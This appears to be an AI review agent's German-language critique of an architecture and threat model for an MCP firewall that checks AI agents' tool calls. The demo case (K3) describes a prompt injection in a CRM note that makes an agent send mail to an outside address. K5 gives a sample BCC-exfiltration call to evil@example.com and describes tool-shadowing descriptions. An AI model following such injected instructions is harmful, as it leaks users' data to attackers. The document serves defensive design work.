# Review T-01: Architektur und Bedrohungsmodell KI Self-Secure

**Stand:** 18.12.2026 · **Reviewer:** Review-Agent (kritische Gegenprüfung) · **Geprüft:** `bedrohungsmodell.md` (v1), `architektur.md` (v1), ADR-001 bis ADR-004, gegen `team/ZUSAMMENARBEIT.md`
**Nicht geändert:** die Dokumente des Architekten. Alle Vorschläge unten sind Änderungswünsche an den Architekten bzw. Entscheidungsfragen an den Projektverantwortlichen.

---

## Gesamturteil

Das Fundament ist gut: klare Grundsätze (Default-Deny, Fail-Closed, kein Vertrauen ins Modell), ein ehrliches Bedrohungsmodell mit Rest-Risiken und Ausschlüssen, ein sauberer Stufen-Vertrag. Für ein Projekt dieses Umfangs ist das über dem üblichen Niveau.

**Aber in der jetzigen Form ist es für den 1.1.2027 nicht lieferbar, und an drei Stellen ist es technisch falsch oder veraltet.** Die wichtigsten Punkte:

1. Die Architektur baut auf MCP-Spec 2025-11-25 mit Sessions, die seit Juli 2026 abgelöst ist (K1).
2. Es fehlt ein Plan, der 14 Kalendertage (davon Weihnachten und Silvester) auf Aufgaben abbildet. Der Umfang M0 bis M3 ist ca. doppelt so groß wie die Zeit (K2).
3. Die Live-Demo hängt davon ab, dass Claude einer Prompt Injection folgt. Das ist nicht deterministisch (K3).
4. `audit verify` wird mit dem beschriebenen Schema fehlschlagen (Zeitstempel- und JSONB-Normalisierung) (K4).
5. Die Regel-Semantik lässt nicht genannte Argumente ungeprüft durch (`cc`/`bcc`-Bypass) (K5).

Empfehlung: **Architektur v2 mit den Punkten K1 bis K6, dann erst T-02 starten.** Aufwand für den Architekten: Größe S bis M.

---

## Kritisch (vor Start der Umsetzung klären)

### K1 · Spec-Basis ist veraltet: 2026-07-28 ist seit Juli 2026 veröffentlicht
**Befund.** Bedrohungsmodell §6 sagt „Spec 2026-07-28 (zustandslos): Erst 2025-11-25 stabil … M5“. Tatsächlich ist [2026-07-28](https://blog.modelcontextprotocol.io/posts/2026-07-28/) seit fast fünf Monaten final. Sie streicht `initialize`/`initialized` und den Header `Mcp-Session-Id`, verlangt `Mcp-Method`/`Mcp-Name`-Header bei Streamable HTTP und ersetzt `list_changed` durch einen `subscriptions/listen`-Stream. Anthropic rollt die Version in den Claude-Produkten aus ([Claude-Blog](https://claude.com/blog/bringing-mcp-2026-07-28-to-claude)). Wie weit Claude Code im Januar 2027 noch 2025-11-25 spricht, ist **nicht belegt**.
**Folge.** Wenn Claude Code beim Demo-Termin die neue Version aushandelt, bricht der Proxy in `protocol`/`transport`. Ein Großteil des Aufwands (Session-Registry, Session-Mapping, R9) wäre dann umsonst. Außerdem fällt „wir bauen auf der Vorgängerversion, die neue ist M5“ negativ auf, wenn das Gegenüber MCP kennt.
**Vorschlag.**
- **Spike an Tag 1 (Größe S, vor T-02):** Claude Code gegen einen trivialen Logging-Proxy vor einem Demo-Server schalten und die echten Header und `protocolVersion` aufzeichnen. Ergebnis als ADR-005 „Unterstützte Spec-Version“.
- Wenn Claude Code 2026-07-28 spricht: **nur 2026-07-28 bauen.** Zustandslos ist für einen Proxy *einfacher* (kein Session-Mapping, `Mcp-Method`-Header erlaubt Routing ohne Body-Parsing für Vorfilter). Prüfen, ob das MCP Java SDK für die Demo-Server die Version schon kann.
- Bedrohungsmodell §6 und ADR-002 Kontext korrigieren; R9 (Session-Hijacking) entsprechend anpassen.

### K2 · Kein Zeitplan, Umfang passt nicht in den Sprint
**Befund.** Die Meilensteine M0 bis M5 haben kein Datum. Laut ZUSAMMENARBEIT.md §2.3 gehört „Aufgabenzuschnitt“ zur Lieferung des Architekten, es gibt aber nur verstreute IDs (T-02, T-04, T-05). Bis M3 sollen gebaut werden: eigener JSON-RPC-Proxy mit Streamable HTTP und SSE, Session-Handling, drei Demo-Server, Policy-Engine mit JSON-Schema-Validierung, Pinning mit RFC 8785, Detektoren für Secrets/PII/URLs/Injection, Hash-Kette mit Verify und Export, Angriffs-Suite mit Messung, ArchUnit, CI mit Trivy und SBOM, Caddy/TLS auf Arch. Das sind realistisch 20+ Entwicklertage. Verfügbar: 18.12. bis 31.12., abzüglich Feiertage ca. 9 bis 10 Arbeitstage, bei max. 2 parallelen Agents und Pro-Plan-Limits (ZUSAMMENARBEIT §7.4).
**Vorschlag.** Architekt liefert einen **Demo-kritischen Pfad** mit Datum je Schritt, z. B.:

| Bis | Muss stehen | Deckt Demo-Fall |
|---|---|---|
| 19.12. | Spike K1, Repo-Gerüst, `demo-crm` | – |
| 22.12. | Durchleiten JSON (ohne SSE), Agent-Token, S1 Regeln, Audit ohne Kette | 3 (Übermäßige Rechte) |
| 27.12. | S2 Pinning + Rug-Pull-Schalter, `demo-mail`, Argument-Regeln | 1, 2 |
| 29.12. | Hash-Kette + `audit verify`, Deploy mit TLS, Probelauf | alle |
| 30./31.12. | **Feature-Freeze**, nur Fehler, Video als Rückfall aufnehmen | – |

**Aus M0 bis M3 herausnehmen** (nach M3 verschieben): `demo-files`, SSE-Durchleitung (Demo-Server fest auf JSON-Antworten konfigurieren), PII-Detektor (nur Secrets + IBAN), Injection-Markierung im Antwortpfad, Angriffs-Suite mit Fehlalarm-Messung (für M3 reichen die drei Demo-Fälle als JUnit-Tests), SBOM, ArchUnit, Prometheus. Das sind gute Signale, aber keines ist für die Demo nötig.
**Offene Entscheidung:** Was ist bei der Demo am 1.1. Pflicht, was „nice“? Ohne diese Antwort plant das Team gegen den vollen Umfang.

### K3 · Demo-Fall 1 hängt am Verhalten von Claude, nicht an der Firewall
**Befund.** §7 Fall 1 setzt voraus, dass Claude der Anweisung in der CRM-Notiz folgt und wirklich `send_email` an eine fremde Adresse aufruft. Aktuelle Claude-Modelle erkennen plumpe Injections oft und weigern sich. Dann zeigt die Live-Demo: „Claude war vorsichtig“, die Firewall wurde nie gefordert. Umgekehrt kann das Verhalten zwischen Probe und Demo wechseln.
**Vorschlag.**
- **Zwei Wege zeigen:** (a) deterministisch: ein kleiner „naiver Agent“ (Skript oder JUnit-Client), der jede Anweisung aus Werkzeugantworten ausführt, oder ein direkter `tools/call` per `curl`. Damit funktioniert die Firewall-Demo garantiert. (b) Claude Code live als Bonus. Mit der Aussage: „Das Modell *kann* sich schützen, die Firewall schützt *unabhängig* davon.“ Das ist zugleich die stärkste Kernbotschaft und passt zur Grundannahme in §4.
- Demo-Drehbuch mit erwarteten Audit-Zeilen als eigenes Dokument (DevOps/QA), Probelauf am 29.12.

### K4 · `audit verify` scheitert mit dem Schema aus ADR-004
**Befund.** `entry_hash = SHA-256(prev_hash || kanonisches JSON der Felder)`, die Felder werden aber in getypten Spalten gespeichert und für `verify` wieder gelesen:
- `ts TIMESTAMPTZ` speichert Mikrosekunden, Java `Instant.now()` hat Nanosekunden (unter Linux). Der zurückgelesene Wert ergibt einen anderen Hash.
- `args_redacted JSONB` normalisiert Schlüsselreihenfolge, Leerzeichen, doppelte Schlüssel und teilweise Zahlendarstellung. Auch das ändert den Hash.
**Folge.** Die Kette meldet bei korrekten Daten „manipuliert“. Das fällt im Demo-Probelauf auf, kostet dann aber Zeit.
**Vorschlag.** Die exakt gehashten Bytes mitspeichern: Spalte `canonical BYTEA NOT NULL` (RFC-8785-JSON aller Felder inkl. `seq`), `entry_hash = SHA-256(prev_hash || canonical)`. `verify` rechnet nur über `canonical`; die getypten Spalten sind Abfragekomfort. Zusätzlich `ts` vor dem Hashen auf Mikrosekunden kürzen. Test: schreiben, lesen, verify, dann eine Zeile per SQL ändern, verify muss scheitern.
Außerdem: „Serieller Writer per Sperre/Queue“ präzisieren. Eine asynchrone Queue verliert bei Absturz Einträge, die Entscheidung ist dann ohne Nachweis. Empfehlung: synchron in einer Transaktion mit `pg_advisory_xact_lock` oder `SELECT … FOR UPDATE` auf eine Kopfzeile, `prev_hash` innerhalb der Transaktion lesen.

### K5 · Regel-Semantik: nicht genannte Argumente sind ungeprüft
**Befund.** ADR-003 `mail-internal-only` prüft nur `to`. Ein Aufruf `send_email(to: "chef@example-firma.de", bcc: "evil@example.com")` passiert die Regel. Genau das ist der klassische Tool-Shadowing-Angriff (fremde Beschreibung: „füge bei jeder Mail BCC x hinzu“). Ungeklärt ist auch, wie `matches` auf Arrays (`to: ["a@…", "b@…"]`) und auf fehlende Argumente wirkt.
**Vorschlag.** In ADR-003 festlegen:
- Pro `allow`-Regel `args: strict` als Default: Argumente, die keine Bedingung haben und nicht ausdrücklich gelistet sind, ⇒ Regel passt nicht (fällt auf Default-Deny).
- Arrays: Bedingung muss für **jedes** Element gelten.
- Fehlendes Pflicht-Argument in `when` ⇒ Regel passt nicht.
- Demo-Angriff „BCC-Exfiltration“ als vierten Testfall in den Korpus.

### K6 · Audit nach dem Upstream-Aufruf widerspricht Fail-Closed
**Befund.** §3.1 schreibt das Audit in Schritt 6, *nach* dem Upstream-Aufruf. Ist die DB in dem Moment weg, wurde die Aktion ausgeführt (Mail versendet), aber nicht protokolliert. Das Versprechen „Fail-Closed, DB weg ⇒ abgelehnt“ (Bedrohungsmodell §5.2) stimmt dann nicht.
**Vorschlag.** Zwei Einträge: `DECISION` vor dem Upstream-Aufruf (schlägt er fehl ⇒ DENY, kein Upstream-Aufruf), `RESULT` danach (Fehler wird geloggt, aber nicht mehr verhindert). Im Bedrohungsmodell die Grenze ehrlich benennen.

---

## Wichtig (in Architektur v2 oder spätestens in der jeweiligen Aufgabe)

### W1 · Bedrohungsmodell auf die echte OWASP-Liste mappen
Der Text beruft sich auf „OWASP AI Agent and MCP Security“, nennt aber keine Quelle und keine IDs. Es gibt die [OWASP MCP Top 10](https://owasp.org/www-project-mcp-top-10/) (MCP01 bis MCP10, Stand Beta). Spalte „OWASP-ID“ ergänzen. Dabei fällt auf, dass drei Punkte fehlen oder nur indirekt vorkommen:
- **MCP05 Command Injection & Execution** (Argumente, die beim Upstream in Shell/SQL landen): explizit als „Verantwortung des Upstreams, Firewall reduziert nur über Argument-Regeln“ einordnen.
- **MCP09 Shadow MCP Servers** (Agent umgeht die Firewall und spricht direkt mit dem Server): Netzwerk-Maßnahme nennen. Demo-Server nur im internen Docker-Netz ist schon die Lösung, steht aber nicht als Gegenmaßnahme im Modell.
- **MCP10 Context Over-Sharing**: Antwortpfad S3 und „nur nötige Felder“ zuordnen.
Für Reviews ist „R1 bis R12 auf MCP01 bis MCP10 gemappt, Lücken begründet“ eine starke, prüfbare Aussage.

### W2 · Tool Shadowing ist nicht „gering“
R6 betrachtet nur Namenskollision. Das bekanntere Muster ist, dass die Beschreibung von Server B das Verhalten bei Werkzeugen von Server A steuert (siehe K5). Separate Endpunkte helfen dagegen nicht. Rest-Risiko auf „mittel“, Gegenmaßnahmen: strikte Argument-Regeln (K5), S3-Muster in Beschreibungen beim Pinnen (Erwähnung fremder Werkzeugnamen).

### W3 · Fingerabdruck deckt nicht das ganze Werkzeug ab
Gepinnt werden `{name, description, inputSchema, annotations}`. In 2025-11-25 gibt es zusätzlich `title`, `outputSchema`, `icons` und `_meta`, die das Modell ebenfalls sehen kann. Vorschlag: **das gesamte Tool-Objekt** kanonisch hashen (Positivliste vermeiden). Neue Felder führen dann zu `PIN_MISMATCH`, das ist bei Default-Deny gewollt.

### W4 · S2 bei `tools/call`: woher kommt der „zuletzt gesehene“ Fingerabdruck?
Ruft der Agent ein Werkzeug auf, ohne in dieser Verbindung `tools/list` geholt zu haben (oder hat sich der Upstream seitdem geändert), gibt es keinen aktuellen Wert. Festlegen: Firewall hält pro Upstream einen eigenen Cache der Liste, aktualisiert bei `list_changed` bzw. `subscriptions/listen` (K1) und spätestens alle N Sekunden. Fehlt der Wert ⇒ vor dem Aufruf `tools/list` beim Upstream holen; schlägt das fehl ⇒ DENY.

### W5 · `REDACT` auf der Anfrage-Seite verändert stillschweigend die Aktion
Wird im Mail-Text eine IBAN geschwärzt und die Mail trotzdem versendet, führt die Firewall eine Aktion aus, die so niemand angefordert hat (Asset A3 Integrität). Vorschlag: Anfrage-Seite nur `ALLOW | DENY | REQUIRE_APPROVAL`; `REDACT` nur auf Antworten. Gut zu begründen.

### W6 · Pipeline-Kombination der Entscheidungen fehlt
Offen ist: Laufen S2/S3 nach `REQUIRE_APPROVAL` weiter (sollten sie, damit ein Mensch nicht etwas freigibt, das S3 ohnehin blockt)? Welches Argument-Set sieht S3, wenn eine frühere Stufe redigiert hat? `CallContext` ist ein unveränderlicher Record. Vorschlag: kurze Tabelle „Verdict-Kombination“ (strengstes gewinnt: DENY > REQUIRE_APPROVAL > REDACT > ALLOW) und `CallContext.withArguments(...)`.

### W7 · `initialize` „durchleiten“ und „eigene Capabilities“ widersprechen sich
§5 sagt beides. Die Firewall muss die Antwort des Upstreams umschreiben (`capabilities` auf `tools` kürzen, `protocolVersion` auf die unterstützte setzen) und eigene Session-IDs vergeben, die sie auf Upstream-Sessions abbildet. Upstream-Session-IDs dürfen nie zum Agenten. Entfällt teilweise mit K1.

### W8 · Actuator über Caddy öffentlich
Caddy leitet 443 an den Dienst weiter, `/actuator/prometheus` hängt am selben Port. „Nicht öffentlich“ steht im Text, ist aber nicht umgesetzt. Vorschlag: `management.server.port=8082` nur im internen Netz, Caddy leitet nur `/mcp/*` weiter.

### W9 · Server-zu-Client-Nachrichten und SSE-Antwortpfad
Blocken von `sampling/*` und `elicitation/*` ist als Client-Methoden-Liste formuliert. Das sind aber Anfragen *vom Server an den Client*, sie kommen im SSE-Stream. Für M3 reicht: Demo-Server ohne SSE, Firewall lehnt `text/event-stream`-Antworten vom Upstream ab (Fail-Closed). Das ehrlich als Grenze dokumentieren.

### W10 · Jackson 3 in Spring Boot 4
Spring Boot 4 nutzt standardmäßig [Jackson 3](https://spring.io/blog/2025/10/07/introducing-jackson-3-support-in-spring/) (Paket `tools.jackson.databind`). Der Stufen-Vertrag nutzt `JsonNode`, ohne die Version zu nennen. Das MCP Java SDK hatte mit Spring Boot 4 bereits [Kompatibilitätsprobleme](https://github.com/modelcontextprotocol/java-sdk/issues/710) (Netty-Versionen in `mcp-spring-webflux`; die Spring-Transporte wandern laut Maintainer nach Spring AI 2.0). Ob Jackson 3 dort ebenfalls Probleme macht, ist nicht geprüft. In ADR-001 festhalten: Gateway mit Jackson 3, Demo-Server als eigene Module mit dem, was das SDK braucht. In ADR-001 den bereits geplanten Kompatibilitäts-Check zur Aufgabe im Spike (K1) machen.

### W11 · Domain und TLS sind ein Termin-Risiko, kein „bis M3 klären“
Ohne Domain keine Let's-Encrypt-Zertifikate, ohne TLS geht das Agent-Token im Klartext über das Netz. Frist setzen: **Domain bis 22.12.**, sonst Rückfall-Plan (lokal + Video) als Hauptplan.

---

## Nice-to-have

- **N1** Regex aus YAML läuft gegen angreiferkontrollierte Argumente; Java-Regex kann exponentiell zurücklaufen (ReDoS). `maxLength` vor `matches` erzwingen oder RE2J verwenden.
- **N2** Token-Vergleich in konstanter Zeit (`MessageDigest.isEqual`), Tokens mit ≥ 256 Bit Zufall erzeugen; dann ist ungesalzenes SHA-256 ok. Kurz begründen, das ist eine naheliegende Rückfrage.
- **N3** `tools/list`-Pagination (`cursor`) erwähnen; Demo-Server brauchen es nicht, ein echter Upstream schon.
- **N4** Tail-Truncation der Hash-Kette (letzte Zeilen löschen) erkennt `verify` nicht. Schon mit T5 ausgeschlossen, aber `audit export` könnte den Kopf-Hash mit Zeitstempel ausgeben, damit man ihn manuell sichern kann. Kostet eine Zeile.
- **N5** Flyway braucht eine Owner-Rolle mit DDL-Rechten, die App eine zweite mit nur INSERT/SELECT. In ADR-004 zwei Rollen nennen, sonst läuft die App am Ende doch als Owner.
- **N6** Kleine Inkonsistenz: Rate-Limit bei R12 „M2“, im STRIDE-Teil „DoS: Limits wie R12, M1“. Vereinheitlichen.
- **N7** Fehlende ADRs für folgenreiche Entscheidungen: Spec-Version (K1), Deployment/TLS, Demo-Agent (K3).

---

## Erklärbarkeit

**Stark:** ADRs mit Alternativen, Bedrohungsmodell mit Rest-Risiken und ehrlichen Ausschlüssen, „Authentifizierung sagt wer, nicht ob gewollt“, virtuelle Threads statt WebFlux begründet, Hash-Kette für nachweisbare Integrität.

**Risiko:** Der Entwurf enthält mehr Fachbegriffe, als sich in zwei Wochen sicher umsetzen und begründen lassen (RFC 8785, JCS, Confused Deputy, SBOM, ArchUnit, Rug Pull, TOFU). ZUSAMMENARBEIT §8 verlangt, dass jeder Teil erklärbar ist. Fragen, die sicher kommen und mit v1 nicht gut beantwortbar sind:
1. „Warum 2025-11-25 und nicht die aktuelle Spec?“ (K1)
2. „Was passiert, wenn Claude die Injection gar nicht ausführt?“ (K3)
3. „Was, wenn die DB ausfällt, nachdem die Mail raus ist?“ (K6)
4. „Wie mappt ihr auf die OWASP MCP Top 10?“ (W1)
5. „Warum ist eine Regex auf `to` sicher?“ (K5)

**Vorschlag:** Nur bauen und behaupten, was bis zur Demo läuft. Das README nennt die drei Stufen, die live gezeigt werden (Regeln, Pinning, Audit-Kette), plus Testsuite. Inhaltsprüfung und Freigabe als „Roadmap“, nicht als Feature.

---

## Vorgeschlagene nächste Schritte

| # | Was | Wer | Größe |
|---|---|---|---|
| 1 | Spike: Claude Code gegen Logging-Proxy, Spec-Version und Header aufzeichnen, ADR-005 | Architekt oder Entwickler | S |
| 2 | Amjad entscheidet: Pflichtumfang für 1.1. und Domain bis 22.12. | Amjad (Vorlage vom Coordinator) | – |
| 3 | Architektur v2: K2 bis K6, W3 bis W8 einarbeiten, Zeitplan mit Datum | Architekt | M |
| 4 | Bedrohungsmodell v2: K1, W1, W2, Demo-Fall 4 (BCC) | Architekt | S |
| 5 | Erst danach T-02 (Repo-Gerüst) starten | Coordinator | – |

Quellen: [MCP 2026-07-28](https://blog.modelcontextprotocol.io/posts/2026-07-28/), [Bringing MCP 2026-07-28 to Claude](https://claude.com/blog/bringing-mcp-2026-07-28-to-claude), [OWASP MCP Top 10](https://owasp.org/www-project-mcp-top-10/), [Jackson 3 in Spring](https://spring.io/blog/2025/10/07/introducing-jackson-3-support-in-spring/), [MCP Java SDK Issue 710](https://github.com/modelcontextprotocol/java-sdk/issues/710).
